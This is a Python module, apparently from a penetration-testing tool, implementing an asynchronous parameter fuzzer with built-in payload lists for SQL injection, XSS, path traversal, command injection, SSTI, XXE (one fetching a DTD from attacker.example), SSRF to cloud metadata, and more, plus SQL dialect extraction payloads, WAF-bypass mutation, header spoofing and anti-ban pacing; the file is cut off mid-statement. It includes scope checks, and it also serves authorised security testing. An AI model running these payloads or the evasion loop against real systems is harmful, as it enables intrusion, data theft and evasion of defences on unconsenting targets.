"""
Proxsynth MCP - Parameter Fuzzer / Mini-Intruder Engine
High-performance asynchronous parameter fuzzing with position markers (§...§),
automated baseline differential analysis, and offensive anomaly detection.
"""

import re
import json
import time
import random
import asyncio
import urllib.parse
from typing import Dict, Any, List, Optional, Tuple
import httpx
from backend.user_agents import apply_rotating_user_agent

# Active Fuzzer Job Registry for Abort/Cancellation Control
_active_fuzzer_jobs: Dict[str, asyncio.Event] = {}

def register_fuzzer_job(job_key: str) -> asyncio.Event:
    """Registers an active fuzzer job with a cancellation event."""
    event = asyncio.Event()
    _active_fuzzer_jobs[job_key.lower()] = event
    return event

def unregister_fuzzer_job(job_key: str):
    """Removes a fuzzer job from the active registry."""
    _active_fuzzer_jobs.pop(job_key.lower(), None)

def abort_fuzzer(project: str = "default") -> bool:
    """Signals active fuzzer jobs for this project to abort immediately."""
    aborted = False
    proj_prefix = project.lower().strip()
    for key, event in list(_active_fuzzer_jobs.items()):
        if proj_prefix == "all" or key.startswith(proj_prefix):
            event.set()
            aborted = True
    return aborted

# NOTE: mcp_core.diag is imported lazily (inside the except blocks below), not at
# module level, because mcp_core/tools/*.py import backend.fuzzer at import time;
# a top-level "from mcp_core import diag" here would cycle back into this
# partially-initialized module when backend.fuzzer is imported directly/first
# (e.g. by scripts/check_fuzzer.py) before mcp_core has finished initializing.

# Predefined curated pentest payload dictionaries
BUILTIN_PAYLOADS = {
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "admin'--",
        "' UNION SELECT NULL--",
        "' UNION SELECT 1,2,3,4--",
        "1' AND 1=2--",
        "1' AND (SELECT 1 FROM (SELECT(SLEEP(2)))a)--",
        "1' ORDER BY 1--",
        "1' ORDER BY 20--",
        "1'; WAITFOR DELAY '0:0:5'--",
        "1' AND pg_sleep(5)--",
        "1) OR SLEEP(5)#"
    ],
    "xss": [
        "<script>alert(1)</script>",
        "\"><img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "'\"><svg/onload=alert(1)>",
        "<iframe src=\"javascript:alert(1)\">",
        "<details open ontoggle=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
        "<img src=x onerror=\"alert(document.domain)\">"
    ],
    "traversal": [
        "../../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "....//....//....//etc/passwd",
        "/etc/passwd%00",
        "..%2f..%2f..%2fetc%2fpasswd",
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "/etc/shadow"
    ],
    "cmd_injection": [
        "; id",
        "| whoami",
        "$(id)",
        "; cat /etc/passwd",
        "& whoami",
        "| dir",
        "`whoami`"
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "{{config.items()}}",
        "*{7*7}",
        "#{7*7}",
        "${9*9}",
        "#{6*6}",
        "{{9*9}}",
        "{% print(9*9) %}",
        "[% 6*6 %]",
        "<#assign x=6*6>${x}"
    ],
    "auth_bypass": [
        "admin",
        "root",
        "guest",
        "true",
        "false",
        "0",
        "1",
        "null",
        "undefined",
        "NaN"
    ],
    "business_logic": [
        "-1",
        "-9999",
        "-0.01",
        "0",
        "0.00",
        "0.0000001",
        "0.004",
        "2147483648",
        "9223372036854775808",
        "NaN",
        "Infinity",
        "-Infinity",
        "1e10",
        "1e-10"
    ],
    "mass_assignment": [
        '{"role": "admin"}',
        '{"is_admin": true}',
        '{"isAdmin": true}',
        '{"permissions": ["*"]}',
        '{"verified": true}',
        '{"tier": "enterprise"}',
        '{"balance": 999999}',
        '{"discount": 100}',
        '{"org_id": 1}',
        '{"plan": "unlimited"}'
    ],
    "nosqli": [
        '{"$ne": null}',
        '{"$gt": ""}',
        "';return true;//",
        "[$ne]=1",
        '{"$where": "1==1"}',
        "' || '1'=='1",
        "admin' || 'a'=='a"
    ],
    "xxe": [
        "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
        "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\">]><foo>&xxe;</foo>",
        "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://attacker.example/evil.dtd\"> %xxe;]><foo/>",
        "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"expect://id\">]><foo>&xxe;</foo>"
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:80",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_INFO",
        "http://localhost:22",
        "http://[::1]:80"
    ],
    "crlf": [
        "%0d%0aSet-Cookie:x=1",
        "%0d%0aContent-Length:0",
        "\r\nSet-Cookie:x=1",
        "%0d%0a%0d%0a<script>alert(1)</script>"
    ],
    "open_redirect": [
        "//evil.example",
        "https:evil.example",
        "/\\evil.example",
        "https://trusted.example@evil.example",
        "/%2F/evil.example"
    ]
}

MARKER_REGEX = re.compile(r"§([^§]*)§")

SQL_ERROR_PATTERNS = [
    r"you have an error in your sql syntax",
    r"warning: mysql",
    r"unclosed quotation mark after the character string",
    r"quoted string not properly terminated",
    r"pg_query\(\):",
    r"sqlite3::sqlexception",
    r"ora-01756",
    r"syntax error at or near",
    r"microsoft ole db provider for odbc drivers",
    r"unclosed quotation mark",
    r"incorrect syntax near",
    r"microsoft ole db provider for sql server",
    r"ora-00933",
    r"ora-00936",
    r"oracle error",
    r"sql0104n",
    r"sql0007n",
    r"db2 sql error"
]

SQL_DIALECT_PATTERNS = {
    "POSTGRESQL": [
        r"pg_query\(\):",
        r"syntax error at or near",
        r"postgresql.*error",
        r"unterminated dollar-quoted string",
        r"psycopg2\.",
    ],
    "MYSQL": [
        r"you have an error in your sql syntax",
        r"warning: mysql",
        r"check the manual that corresponds to your (mysql|mariadb) server version",
        r"myodbc",
    ],
    "SQLITE": [
        r"sqlite3::sqlexception",
        r"sqlite error",
        r"unrecognized token:",
        r"near \".*\": syntax error",
    ],
    "ORACLE": [
        r"ora-01756",
        r"ora-00933",
        r"ora-00936",
        r"oracle error",
    ],
    "MSSQL": [
        r"unclosed quotation mark after the character string",
        r"microsoft ole db provider for sql server",
        r"microsoft ole db provider for odbc drivers",
        r"incorrect syntax near",
    ],
}

SQL_DIALECT_EXTRACTION_PAYLOADS = {
    "POSTGRESQL": [
        "' AND 1=CAST(version() AS INT)--",
        "' UNION SELECT NULL,version(),NULL--",
        "'; SELECT pg_sleep(2)--",
    ],
    "MYSQL": [
        "' AND updatexml(1,concat(0x7e,version()),1)--",
        "' UNION SELECT NULL,@@version,NULL--",
        "' AND (SELECT 1 FROM (SELECT(SLEEP(2)))a)--",
    ],
    "SQLITE": [
        "' UNION SELECT NULL,sqlite_version(),NULL--",
        "' AND 1=like('ABC%',UPPER(HEX(RANDOMBLOB(50000000/2))))--",
    ],
    "ORACLE": [
        "' UNION SELECT NULL,banner,NULL FROM v$version--",
        "' AND 1=dbms_pipe.receive_message(('a'),2)--",
    ],
    "MSSQL": [
        "' AND 1=CONVERT(INT,@@version)--",
        "' UNION SELECT NULL,@@version,NULL--",
        "'; WAITFOR DELAY '0:0:2'--",
    ],
}


def detect_sql_dialect(text: str) -> Optional[str]:
    """Identifies specific SQL database engine from error messages or banners."""
    if not text:
        return None
    lower = text.lower()
    for dialect, patterns in SQL_DIALECT_PATTERNS.items():
        for pat in patterns:
            if re.search(pat, lower):
                return dialect
    return None

NOSQL_ERROR_PATTERNS = [
    r"mongoerror",
    r"bsonerror",
    r"mongodb\.driver",
    r"unterminated string in expression",
    r"\$where",
    r"couchbase.*error",
]

CMDI_EVIDENCE_PATTERNS = [
    r"uid=\d+.*gid=\d+",
    r"root:.*:0:0:",
]

# SSTI arithmetic probes: syntax substring -> (operand expression, expected product)
SSTI_ARITHMETIC_PROBES = [
    ("{{7*7}}", 49),
    ("${7*7}", 49),
    ("<%= 7*7 %>", 49),
    ("*{7*7}", 49),
    ("#{7*7}", 49),
    ("${9*9}", 81),
    ("{{9*9}}", 81),
    ("#{6*6}", 36),
    ("[% 6*6 %]", 36),
]


def extract_markers(text: str) -> List[Tuple[int, int, str]]:
    """Finds all instances of §marker§ and returns (start, end, inner_value)."""
    return [(m.start(), m.end(), m.group(1)) for m in MARKER_REGEX.finditer(text)]


def replace_markers(template: str, replacement: str) -> str:
    """Replaces all §...§ markers with the given replacement string."""
    return MARKER_REGEX.sub(replacement, template)


def generate_waf_evasion_variants(
    payload: str,
    strategy: Optional[str] = None,
    vuln_type: Optional[str] = None
) -> List[Dict[str, Any]]:
    """
    Generates multi-tier WAF bypass mutation variants for a security testing payload.
    Delegates core mutation to waf_mutator.mutate_payload (single source of truth) and
    maps strategy names to the legacy variant `type` taxonomy used by the fuzzer loop.
    """
    from backend.waf_mutator import mutate_payload

    variants: List[Dict[str, Any]] = []

    # 1. Core mutations from the unified mutator
    for mut in mutate_payload(raw_payload=payload, vuln_type=vuln_type or "SQLI", strategy=strategy or "ALL").get("mutations", []):
        strat = (mut.get("strategy") or "").upper()
        vtype = {
            "DOUBLE_URL_ENCODE": "DOUBLE_URL_ENCODE",
            "CASE_ALTERNATE": "CASE_RANDOMIZATION",
            "SQL_COMMENT_BREAK": "COMMENT_SPLIT",
            "NULL_BYTE": "NULL_BYTE_PREFIX",
            "JSON_UNICODE": "UNICODE_EXPANSION",
            "UNICODE_HOMOGLYPH": "UNICODE_HOMOGLYPH",
            "WHITESPACE_TWEAK": "WHITESPACE_LINEFEED",
            "CHUNKED": "CHUNKED_TRANSFER_ENCODING",
            "PAYLOAD_SEGMENTATION": "PAYLOAD_SEGMENTATION",
            "HPP": "HTTP_PARAMETER_POLLUTION",
            "OVERLONG_UTF8": "OVERLONG_UTF8",
            "HTML_ENTITY": "HTML_ENTITY",
            "HEX_ENCODE": "HEX_ENCODE",
            "PATH_NORMALIZE": "PATH_NORMALIZE",
            "MULTIPART_SPLIT": "MULTIPART_SPLIT",
            "BASE64_WRAP": "BASE64_WRAP",
        }.get(strat, strat or "MUTATION")
        variants.append({
            "type": vtype,
            "strategy": strat or "MUTATION",
            "payload": mut.get("payload", payload),
            "headers": dict(mut.get("headers") or {}),
            "description": mut.get("description", ""),
        })

    # 2. Legacy compatibility variants
    if " " in payload:
        variants.append({"type": "WHITESPACE_TAB_ENCODE", "strategy": "WHITESPACE_TWEAK", "payload": payload.replace(" ", "%09"), "headers": {}})
        variants.append({"type": "WHITESPACE_PLUS_ENCODE", "strategy": "WHITESPACE_TWEAK", "payload": payload.replace(" ", "+"), "headers": {}})

    if not any(v.get("type") == "CHUNKED_TRANSFER_ENCODING" for v in variants):
        variants.append({"type": "CHUNKED_TRANSFER_ENCODING", "strategy": "CHUNKED", "payload": payload, "headers": {"Transfer-Encoding": "chunked"}})

    gateway_headers = {
        "X-Original-URL": "/admin",
        "X-Rewrite-URL": "/admin",
        "X-Forwarded-For": "127.0.0.1",
        "X-Custom-IP-Authorization": "127.0.0.1",
        "X-Originating-IP": "127.0.0.1",
        "CF-Connecting-IP": "127.0.0.1"
    }
    variants.append({"type": "GATEWAY_HEADER_BYPASS", "strategy": "HEADER_SPOOF", "payload": payload, "headers": gateway_headers})

    if not any(v.get("type") == "UNICODE_EXPANSION" for v in variants):
        uni_variant = payload.replace("'", "%u0027").replace('"', "%u0022").replace("<", "%u003c").replace(">", "%u003e")
        if uni_variant != payload:
            variants.append({"type": "UNICODE_EXPANSION", "strategy": "JSON_UNICODE", "payload": uni_variant, "headers": {}})

    return variants


def has_markers(url: str, body: str, headers: Dict[str, str]) -> bool:
    """Checks whether URL, body, or headers contain the §marker§ delimiter."""
    if MARKER_REGEX.search(url):
        return True
    if body and MARKER_REGEX.search(body):
        return True
    for v in headers.values():
        if MARKER_REGEX.search(str(v)):
            return True
    return False


_GENERIC_REFLECTION_WORDS = frozenset({
    "0", "1", "true", "false", "null", "none", "admin", "user", "test", "root", "guest", "id", "name", "page"
})


def _inject_payload_without_markers(
    base_url: str,
    body: str,
    headers: Dict[str, str],
    payload: str,
) -> Tuple[str, str, Dict[str, str]]:
    """
    Fallback injector when a request has no §...§ markers.
    Injects the payload into URL query parameters, JSON body keys, or form body
    parameters instead of sending an unmutated request.
    """
    req_url = base_url
    req_body = body
    req_headers = dict(headers)

    parsed = urllib.parse.urlparse(base_url)
    if parsed.query:
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        mutated_qs = {k: [payload] for k in qs}
        req_url = urllib.parse.urlunparse(
            parsed._replace(query=urllib.parse.urlencode(mutated_qs, doseq=True))
        )
        return req_url, req_body, req_headers

    if body and body.strip():
        try:
            body_json = json.loads(body)
            if isinstance(body_json, dict) and body_json:
                mutated_json = {k: payload for k in body_json}
                return req_url, json.dumps(mutated_json), req_headers
        except Exception:
            pass

        if "=" in body:
            form_qs = urllib.parse.parse_qs(body, keep_blank_values=True)
            if form_qs:
                mutated_form = {k: [payload] for k in form_qs}
                return req_url, urllib.parse.urlencode(mutated_form, doseq=True), req_headers

    # No query params and no structured body: append a canary query parameter
    sep = "&" if "?" in base_url else "?"
    req_url = f"{base_url}{sep}{urllib.parse.urlencode({'fuzz': payload})}"
    return req_url, req_body, req_headers


def _build_fuzz_request(
    base_url: str,
    body: str,
    headers: Dict[str, str],
    payload: str,
    markers_present: bool,
) -> Tuple[str, str, Dict[str, str]]:
    """Builds mutated (url, body, headers) using §markers§ when present or fallback parameter injection."""
    if markers_present:
        return (
            replace_markers(base_url, payload),
            replace_markers(body, payload),
            {k: replace_markers(str(v), payload) for k, v in headers.items()},
        )
    return _inject_payload_without_markers(base_url, body, headers, payload)


def detect_anomalies(
    payload: str,
    response_text: str,
    baseline_text: str,
    status: Optional[int],
    baseline_status: Optional[int],
    duration_ms: float,
    baseline_duration_ms: float,
    baseline_length: Optional[int] = None,
) -> List[str]:
    """
    Pure, synchronous anomaly-detection helper shared by the fuzz worker.
    Compares a single attack response against the recorded baseline and returns
    the list of anomaly tags that apply. No network / IO: safe to unit test.
    """
    anomalies: List[str] = []
    text = response_text or ""
    baseline = baseline_text or ""
    lower_text = text.lower()

    # 1. Reflected payload (ignore short/generic tokens that appear in normal responses)
    stripped_payload = (payload or "").strip()
    if (
        len(stripped_payload) >= 4
        and stripped_payload.lower() not in _GENERIC_REFLECTION_WORDS
        and payload in text
    ):
        anomalies.append("REFLECTED")

    # 2. Status code shift
    if baseline_status and status is not None and status != baseline_status:
        anomalies.append(f"STATUS_{status}")

    # 3. High length delta (> 250 bytes)
    eff_baseline_len = baseline_length if baseline_length is not None else len(baseline)
    delta = len(text) - eff_baseline_len
    if abs(delta) > 250:
        anomalies.append("DELTA_LENGTH")

    # 4. Latency anomaly (e.g. sleep payload taking > 1800ms while baseline was < 600ms)
    if duration_ms > 1800 and baseline_duration_ms < 600:
        anomalies.append("TIME_DELAY")

    # 5. SQL error leaks
    for pattern in SQL_ERROR_PATTERNS:
        if re.search(pattern, lower_text):
            anomalies.append("SQL_ERROR_LEAK")
            break

    # 6. NoSQL error signatures
    for pattern in NOSQL_ERROR_PATTERNS:
        if re.search(pattern, lower_text):
            anomalies.append("NOSQL_ERROR_LEAK")
            break

    # 7. Command-injection evidence (id / /etc/passwd leakage)
    for pattern in CMDI_EVIDENCE_PATTERNS:
        if re.search(pattern, text):
            anomalies.append("CMDI_EVIDENCE")
            break

    # 8. SSTI arithmetic evaluation: generalized beyond the hard-coded 7*7 -> 49.
    # Keep the backward-compatible SSTI_EVALUATED_49 tag for that specific case,
    # and emit a general SSTI_EVALUATED tag for other arithmetic probes.
    for probe_syntax, product in SSTI_ARITHMETIC_PROBES:
        if probe_syntax in payload:
            product_str = str(product)
            expr_match = re.search(r"\d+\s*\*\s*\d+", probe_syntax)
            raw_expr = expr_match.group(0) if expr_match else None
            # Confirm the server *evaluated* the template expression: the product
            # appears where the baseline lacked it AND the raw expression (e.g.
            # '7*7') is absent from the response. The expression-absent check
            # prevents a bare numeric substring (an id, price, or reflected
            # payload) from escalating to a CONFIRMED/HIGH SSTI finding.
            evaluated = (
                product_str in text
                and product_str not in baseline
                and (raw_expr is None or raw_expr not in text)
            )
            if evaluated:
                if product == 49:
                    if "SSTI_EVALUATED_49" not in anomalies:
                        anomalies.append("SSTI_EVALUATED_49")
                else:
                    if "SSTI_EVALUATED" not in anomalies:
                        anomalies.append("SSTI_EVALUATED")

    return anomalies


async def run_fuzz_attack(
    base_url: str,
    method: str = "GET",
    headers: Optional[Dict[str, str]] = None,
    body: Optional[str] = "",
    payloads: Optional[List[str]] = None,
    concurrency: int = 5,
    delay_ms: Optional[float] = None,
    jitter_ms: Optional[float] = None,
    upstream_proxy: Optional[str] = None,
    project: str = "default",
    agent_id: str = "primary_agent",
    auto_evade_waf: bool = True,
    payload_type: Optional[str] = None
) -> Dict[str, Any]:
    """
    Executes a multi-threaded parameter fuzzing attack with automatic baseline comparison,
    adaptive rate-limiting, randomized jitter, and smart multi-tier WAF auto-evasion.
    """
    body = body or ""
    payloads = payloads or BUILTIN_PAYLOADS["sqli"]
    method = method.upper().strip()

    # Determine baseline template by stripping markers and keeping inner default value
    baseline_url = MARKER_REGEX.sub(r"\1", base_url)

    async def _scope_check_url(target: str):
        try:
            from backend.scope_policy import check_outbound_scope
            return await check_outbound_scope(project or "default", target)
        except Exception as _scope_ex:
            return False, f"OUT_OF_SCOPE: scope evaluation error: {_scope_ex}"

    # Fail-closed unified scope gate BEFORE custom-header injection / baseline request.
    _scope_ok, _scope_reason = await _scope_check_url(baseline_url)
    if not _scope_ok:
        _blocked_msg = f"Blocked by Proxynth Scope Guard: {_scope_reason}"
        return {
            "status": "OUT_OF_SCOPE",
            "blocked": True,
            "code": "OUT_OF_SCOPE",
            "reason": _scope_reason,
            "error": _scope_reason,
            "message": _blocked_msg,
            "baseline": {},
            "total_payloads": 0,
            "anomalies_detected": 0,
            "aborted": False,
            "results": [],
            "vulnerabilities_confirmed": 0,
            "anomalies": [],
            "summary": _blocked_msg,
        }

    headers = headers or {}
    try:
        from backend.custom_headers import apply_custom_headers
        headers = apply_custom_headers(headers, project, baseline_url)
    except Exception:
        pass

    # Determine effective rate limiting delay & jitter
    eff_delay = delay_ms
    if eff_delay is None:
        try:
            from backend.database import SessionLocal, Project
            db_p = SessionLocal()
            p_obj = db_p.query(Project).filter(Project.name == project.lower()).first()
            if p_obj and p_obj.delay_ms and p_obj.delay_ms > 0:
                eff_delay = float(p_obj.delay_ms)
            db_p.close()
        except Exception:
            pass
    if eff_delay is None:
        eff_delay = 50.0  # Default 50ms pacing between requests to avoid Imperva bans

    eff_jitter = jitter_ms if jitter_ms is not None else (eff_delay * 0.5)

    proxy_kwargs = {}
    if upstream_proxy and upstream_proxy.strip():
        proxy_kwargs["proxy"] = upstream_proxy.strip()
    else:
        proxy_kwargs["proxy"] = None
        proxy_kwargs["trust_env"] = False

    # Baseline template prepared above (baseline_url / baseline_body / baseline_headers)
    baseline_body = MARKER_REGEX.sub(r"\1", body)
    baseline_headers = {k: MARKER_REGEX.sub(r"\1", str(v)) for k, v in headers.items()}
    apply_rotating_user_agent(baseline_headers)

    markers_present = has_markers(base_url, body, headers)

    # 1. Baseline Request & Concurrent Attacks with shared connection-pooled client
    baseline_result = {
        "status_code": 0,
        "length": 0,
        "text_length": 0,
        "duration_ms": 0,
        "response_body_preview": ""
    }

    sem = asyncio.Semaphore(concurrency)
    results: List[Dict[str, Any]] = []

    # Register active job for abort capability
    job_key = f"{project.lower()}_{int(time.time() * 1000)}"
    abort_event = register_fuzzer_job(job_key)

    try:
        limits = httpx.Limits(max_keepalive_connections=concurrency, max_connections=concurrency * 2, keepalive_expiry=30.0)
        async with httpx.AsyncClient(verify=False, follow_redirects=False, timeout=20.0, limits=limits, **proxy_kwargs) as client:
            from backend.custom_headers import request_with_safe_redirects
            from backend.intercept_manager import async_check_scope as _fz_scope_check
            # 1. Baseline Request
            try:
                t0 = time.time()
                content_bytes = baseline_body.encode("utf-8") if baseline_body else None
                res = await request_with_safe_redirects(
                    client,
                    method,
                    baseline_url,
                    headers=baseline_headers,
                    content=content_bytes,
                    project=project,
                    scope_checker=_fz_scope_check,
                )
                dur = int((time.time() - t0) * 1000)
                full_baseline_text = res.text or ""
                baseline_result = {
                    "status_code": res.status_code,
                    "length": len(res.content),
                    "text_length": len(full_baseline_text),
                    "duration_ms": dur,
                    "response_body_preview": full_baseline_text[:500]
                }
            except Exception as ex:
                baseline_result["error"] = str(ex)
    
            # 2. Concurrently execute attacks
            async def _fuzz_worker(index: int, payload: str):
                if abort_event.is_set():
                    return
                req_url, req_body, req_headers = _build_fuzz_request(
                    base_url, body, headers, payload, markers_present
                )
                apply_rotating_user_agent(req_headers)

                # Fail-closed scope check of the actual mutated request target BEFORE send.
                _req_ok, _req_reason = await _scope_check_url(req_url)
                if not _req_ok:
                    results.append({
                        "id": index + 1,
                        "payload": payload,
                        "status_code": None,
                        "duration_ms": 0,
                        "length": 0,
                        "delta": 0,
                        "anomalies": ["OUT_OF_SCOPE"],
                        "error": f"Blocked by Proxynth Scope Guard: {_req_reason}",
                        "preview": ""
                    })
                    return

                async with sem:
                    if abort_event.is_set():
                        return
                    # Rate Limiting & Anti-Ban Pacing
                    if eff_delay > 0 or eff_jitter > 0:
                        jit = random.uniform(0, max(0.0, eff_jitter)) if eff_jitter > 0 else 0.0
                        sleep_time = max(0.0, (eff_delay + jit) / 1000.0)
                        if sleep_time > 0:
                            await asyncio.sleep(sleep_time)
                    item = {
                        "id": index + 1,
                        "payload": payload,
                        "status_code": None,
                        "duration_ms": 0,
                        "length": 0,
                        "delta": 0,
                        "anomalies": [],
                        "error": None,
                        "preview": ""
                    }
                    try:
                        t0 = time.time()
                        b_bytes = req_body.encode("utf-8") if req_body else None
                        resp = await request_with_safe_redirects(
                            client,
                            method,
                            req_url,
                            headers=req_headers,
                            content=b_bytes,
                            project=project,
                            scope_checker=_fz_scope_check,
                        )
                        dur = int((time.time() - t0) * 1000)
                        resp_len = len(resp.content)
                        delta = resp_len - baseline_result["length"]
                        item["status_code"] = resp.status_code
                        item["duration_ms"] = dur
                        item["length"] = resp_len
                        item["delta"] = delta
                        text = resp.text or ""
                        item["preview"] = text[:600]
    
                        # Anomaly Heuristics (delegated to the pure, unit-testable helper)
                        lower_text = text.lower()
                        anomalies = detect_anomalies(
                            payload=payload,
                            response_text=text,
                            baseline_text=baseline_result.get("response_body_preview", ""),
                            status=resp.status_code,
                            baseline_status=baseline_result["status_code"],
                            duration_ms=dur,
                            baseline_duration_ms=baseline_result["duration_ms"],
                            baseline_length=baseline_result.get("text_length"),
                        )

                        # Feedback-Driven Dialect Auto-Pivot Loop
                        if "SQL_ERROR_LEAK" in anomalies:
                            dialect = detect_sql_dialect(text)
                            if dialect:
                                if f"SQL_DIALECT_{dialect}" not in anomalies:
                                    anomalies.append(f"SQL_DIALECT_{dialect}")
                                extraction_payloads = SQL_DIALECT_EXTRACTION_PAYLOADS.get(dialect, [])
                                if extraction_payloads:
                                    pivot_p = extraction_payloads[0]
                                    pivot_url, pivot_body, _ = _build_fuzz_request(
                                        base_url, body, headers, pivot_p, markers_present
                                    )
                                    try:
                                        _pivot_ok, _ = await _scope_check_url(pivot_url)
                                        if not _pivot_ok:
                                            raise PermissionError("OUT_OF_SCOPE: pivot target blocked")
                                        p_resp = await request_with_safe_redirects(
                                            client,
                                            method,
                                            pivot_url,
                                            headers=req_headers,
                                            content=pivot_body.encode("utf-8") if pivot_body else None,
                                            project=project,
                                            scope_checker=_fz_scope_check,
                                        )
                                        p_text = p_resp.text or ""
                                        p_lower = p_text.lower()
                                        if any(sig in p_lower for sig in ["ubuntu", "debian", "postgres", "mysql", "mariadb", "sqlite", "oracle", "microsoft sql", "version"]) or (p_resp.status_code < 400 and p_resp.status_code != resp.status_code):
                                            anomalies.append(f"SQL_DIALECT_EXTRACTION_CONFIRMED_{dialect}")
                                            item["dialect_extraction"] = {
                                                "dialect": dialect,
                                                "extraction_payload": pivot_p,
                                                "status_code": p_resp.status_code,
                                                "preview": p_text[:300]
                                            }
                                    except Exception:
                                        pass
    
                        # 7. Adaptive WAF Auto-Evasion Engine (fingerprint -> bandit strategy -> outcome feedback)
                        if auto_evade_waf and (resp.status_code == 403 or any(w in lower_text for w in ["blocked by cloudflare", "access denied", "waf", "imperva", "security violation"])):
                            anomalies.append("WAF_BLOCKED")
                            try:
                                from backend.waf_mutator import (
                                    analyze_waf_response,
                                    select_bypass_strategy,
                                    record_bypass_outcome,
                                    get_waf_profile,
                                )
                                waf_host = urllib.parse.urlparse(base_url).netloc.lower()
                                waf_vuln = (payload_type or "SQLI").upper()
                                waf_analysis = analyze_waf_response(
                                    status_code=resp.status_code,
                                    headers=dict(resp.headers),
                                    body=text
                                )
                                vendor = (
                                    waf_analysis["vendors"][0]["vendor"]
                                    if waf_analysis.get("vendors") else "UNKNOWN"
                                )
                                item["waf_analysis"] = {
                                    "vendor": vendor,
                                    "is_blocked_response": waf_analysis.get("is_blocked_response", True),
                                    "waf_detected": waf_analysis.get("waf_detected", False)
                                }
                                profile = get_waf_profile(project=project, host=waf_host)
                                ordered_strategies = select_bypass_strategy(profile, vuln_type=waf_vuln, top_k=6)
                                strategy_filter = ",".join(ordered_strategies) if ordered_strategies else None
                                evasion_variants = generate_waf_evasion_variants(
                                    payload, strategy=strategy_filter, vuln_type=waf_vuln
                                )
                                attempts = []
                                for ev in evasion_variants:
                                    ev_url, ev_body, _ = _build_fuzz_request(
                                        base_url, body, headers, ev["payload"], markers_present
                                    )
                                    ev_hdrs = dict(req_headers)
                                    ev_hdrs.update(ev.get("headers", {}))
                                    ev_strategy = (ev.get("strategy") or ev.get("type") or "UNKNOWN").upper()
                                    try:
                                        _ev_ok, _ = await _scope_check_url(ev_url)
                                        if not _ev_ok:
                                            raise PermissionError("OUT_OF_SCOPE: evasion target blocked")
                                        ev_resp = await request_with_safe_redirects(
                                            client,
                                            method,
                                            ev_url,
                                            headers=ev_hdrs,
                                            content=ev_body.encode("utf-8") if ev_body else None,
                                            project=project,
                                            scope_checker=_fz_scope_check,
                                        )
                                        succeeded = (
                                            ev_resp.status_code != 403
                                            and ev_resp.status_code != resp.status_code
                                            and ev_resp.status_code < 400
                                        )
                                        attempts.append({"strategy": ev_strategy, "status": ev_resp.status_code, "success": succeeded})
                                        # Feed the bandit with real outcome feedback
                                        if ev_strategy not in ("HEADER_SPOOF", "GATEWAY_HEADER_BYPASS"):
                                            record_bypass_outcome(
                                                project=project,
                                                host=waf_host,
                                                vendor=vendor,
                                                vuln_type=waf_vuln,
                                                strategy=ev_strategy,
                                                success=succeeded
                                            )
                                        if succeeded:
                                            anomalies.append(f"WAF_BYPASS_CONFIRMED_{ev['type']}")
                                            item["evasion_success"] = {
                                                "technique": ev["type"],
                                                "strategy": ev_strategy,
                                                "vendor": vendor,
                                                "evasion_payload": ev["payload"],
                                                "status_code": ev_resp.status_code
                                            }
                                            # Persist successful WAF-generated payload bound to vendor
                                            try:
                                                from backend.payload_database import import_custom_payload
                                                import_custom_payload(
                                                    payload=ev["payload"],
                                                    vuln_category=waf_vuln,
                                                    tech_stack="ALL",
                                                    param_context="ALL",
                                                    description=f"Auto-generated WAF bypass ({ev_strategy}) for {vendor}",
                                                    tags=f"waf-bypass,{vendor.lower().replace(' ', '_')},{ev_strategy.lower()}",
                                                    source="WAF_ADAPTIVE",
                                                    waf_vendor=vendor
                                                )
                                            except Exception:
                                                pass
                                            break
                                    except Exception:
                                        attempts.append({"strategy": ev_strategy, "status": None, "success": False})
                                        if ev_strategy not in ("HEADER_SPOOF", "GATEWAY_HEADER_BYPASS"):
                                            record_bypass_outcome(
                                                project=project,
                                                host=waf_host,
                                                vendor=vendor,
                                                vuln_type=waf_vuln,
                                                strategy=ev_strategy,
                                                success=False
                                            )
                                item["waf_evasion_attempts"] = attempts
                            except Exception:
                                from mcp_core import diag
                                diag.exc("fuzzer: adaptive WAF evasion loop failed")
    
                        item["anomalies"] = anomalies
    
                        if anomalies:
                            try:
                                from backend.forward_proxy import _dispatch_log
                                from backend.database import SessionLocal, CapturedPayload
                                import urllib.parse
                                parsed_fz = urllib.parse.urlparse(req_url)
                                is_critical = any(a in ["SQL_ERROR_LEAK", "SSTI_EVALUATED_49", "SSTI_EVALUATED", "NOSQL_ERROR_LEAK", "CMDI_EVIDENCE"] for a in anomalies)
                                await _dispatch_log({
                                    "project": project,
                                    "agent_id": agent_id,
                                    "source": "FUZZER",
                                    "method": method,
                                    "url": req_url,
                                    "host": parsed_fz.netloc,
                                    "path": parsed_fz.path or "/",
                                    "status_code": resp.status_code,
                                    "duration_ms": dur,
                                    "request_headers": req_headers,
                                    "request_body": req_body,
                                    "response_headers": dict(resp.headers),
                                    "response_body": text,
                                    "reasoning": f"[Parameter Fuzzer Anomaly: {', '.join(anomalies)}] Payload: {payload}",
                                    "flag_status": "CONFIRMED" if is_critical else "POTENTIAL",
                                    "finding_title": f"Fuzzing Anomaly Detected: {', '.join(anomalies)}",
                                    "finding_severity": "HIGH" if is_critical else "MEDIUM",
                                    "payload_hint": payload
                                })
    
                                # Directly persist to Payload Vault (CapturedPayload)
                                db = SessionLocal()
                                try:
                                    cap = CapturedPayload(
                                        project=project,
                                        agent_id=agent_id,
                                        vuln_type=payload_type.upper() if payload_type else "CUSTOM",
                                        target_param="fuzzy_parameter",
                                        raw_payload=payload,
                                        mutation_type="FUZZ_ANOMALY",
                                        target_url=req_url,
                                        http_method=method,
